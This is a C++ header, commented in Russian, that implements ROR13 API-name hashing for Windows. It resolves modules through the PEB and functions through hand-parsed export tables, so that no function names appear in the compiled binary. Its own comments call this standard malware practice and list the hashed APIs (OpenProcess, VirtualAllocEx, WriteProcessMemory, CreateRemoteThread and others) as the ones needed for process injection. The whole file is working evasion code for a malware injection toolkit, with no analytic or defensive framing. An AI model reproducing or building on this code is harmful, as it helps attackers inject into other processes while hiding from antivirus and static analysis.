#pragma once
#include <Windows.h>
#include <winternl.h>

// ROR13 хеширование (стандарт в малваре)
// НЕТ строк в бинарнике - только хеши
namespace APIHash {
    
    // Compile-time ROR13 hash
    constexpr DWORD ror13(DWORD value) {
        return (value >> 13) | (value << 19);
    }

    constexpr DWORD hash(const char* str, DWORD hash = 0) {
        return (*str == 0) ? hash : APIHash::hash(str + 1, ror13(hash) + *str);
    }

    // Runtime hash
    inline DWORD hashRuntime(const char* str) {
        DWORD h = 0;
        while (*str) {
            h = ror13(h) + *str;
            str++;
        }
        return h;
    }

    // Предвычисленные хеши (compile-time)
    namespace Hashes {
        // Модули
        constexpr DWORD kernel32_dll = hash("kernel32.dll");
        constexpr DWORD ntdll_dll = hash("ntdll.dll");
        
        // Критичные функции для инжекции
        constexpr DWORD OpenProcess = hash("OpenProcess");
        constexpr DWORD VirtualAllocEx = hash("VirtualAllocEx");
        constexpr DWORD VirtualProtectEx = hash("VirtualProtectEx");
        constexpr DWORD WriteProcessMemory = hash("WriteProcessMemory");
        constexpr DWORD ReadProcessMemory = hash("ReadProcessMemory");
        constexpr DWORD CreateRemoteThread = hash("CreateRemoteThread");
        constexpr DWORD VirtualFreeEx = hash("VirtualFreeEx");
        constexpr DWORD CloseHandle = hash("CloseHandle");
        constexpr DWORD GetExitCodeThread = hash("GetExitCodeThread");
        constexpr DWORD WaitForSingleObject = hash("WaitForSingleObject");
        constexpr DWORD LoadLibraryA = hash("LoadLibraryA");
        constexpr DWORD GetProcAddress = hash("GetProcAddress");
    }

    // Поиск модуля через PEB (без строк)
    inline HMODULE GetModuleByHash(DWORD moduleHash) {
#ifdef _WIN64
        PPEB peb = reinterpret_cast<PPEB>(__readgsqword(0x60));
#else
        PPEB peb = reinterpret_cast<PPEB>(__readfsdword(0x30));
#endif
        
        PLIST_ENTRY moduleList = &peb->Ldr->InMemoryOrderModuleList;
        PLIST_ENTRY current = moduleList->Flink;

        while (current != moduleList) {
            PLDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
            
            if (entry->BaseDllName.Buffer) {
                char moduleName[256] = { 0 };
                int len = WideCharToMultiByte(CP_ACP, 0, entry->BaseDllName.Buffer, 
                                             entry->BaseDllName.Length / sizeof(WCHAR), 
                                             moduleName, sizeof(moduleName), NULL, NULL);
                
                if (len > 0) {
                    // Lowercase
                    for (int i = 0; i < len; i++) {
                        if (moduleName[i] >= 'A' && moduleName[i] <= 'Z')
                            moduleName[i] += 32;
                    }
                    
                    if (hashRuntime(moduleName) == moduleHash) {
                        return reinterpret_cast<HMODULE>(entry->DllBase);
                    }
                }
            }
            current = current->Flink;
        }
        return nullptr;
    }

    // Парсинг Export Table вручную (без GetProcAddress)
    inline FARPROC GetProcByHash(HMODULE hModule, DWORD functionHash) {
        if (!hModule) return nullptr;

        PIMAGE_DOS_HEADER dosHeader = reinterpret_cast<PIMAGE_DOS_HEADER>(hModule);
        if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;

        PIMAGE_NT_HEADERS ntHeaders = reinterpret_cast<PIMAGE_NT_HEADERS>(
            reinterpret_cast<BYTE*>(hModule) + dosHeader->e_lfanew);
        if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) return nullptr;

        DWORD exportDirRVA = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
        if (!exportDirRVA) return nullptr;

        PIMAGE_EXPORT_DIRECTORY exportDir = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(
            reinterpret_cast<BYTE*>(hModule) + exportDirRVA);

        DWORD* nameRVAs = reinterpret_cast<DWORD*>(reinterpret_cast<BYTE*>(hModule) + exportDir->AddressOfNames);
        WORD* ordinals = reinterpret_cast<WORD*>(reinterpret_cast<BYTE*>(hModule) + exportDir->AddressOfNameOrdinals);
        DWORD* functionRVAs = reinterpret_cast<DWORD*>(reinterpret_cast<BYTE*>(hModule) + exportDir->AddressOfFunctions);

        for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
            const char* functionName = reinterpret_cast<const char*>(
                reinterpret_cast<BYTE*>(hModule) + nameRVAs[i]);
            
            if (hashRuntime(functionName) == functionHash) {
                DWORD funcRVA = functionRVAs[ordinals[i]];
                
                // Проверка на forwarded export
                if (funcRVA >= exportDirRVA && 
                    funcRVA < exportDirRVA + ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size) {
                    return nullptr; // Forwarded - не поддерживаем
                }
                
                return reinterpret_cast<FARPROC>(reinterpret_cast<BYTE*>(hModule) + funcRVA);
            }
        }
        return nullptr;
    }

    // Обёртки для удобства
    template<typename T>
    inline T GetFunc(DWORD moduleHash, DWORD functionHash) {
        HMODULE hMod = GetModuleByHash(moduleHash);
        if (!hMod) return nullptr;
        return reinterpret_cast<T>(GetProcByHash(hMod, functionHash));
    }
}
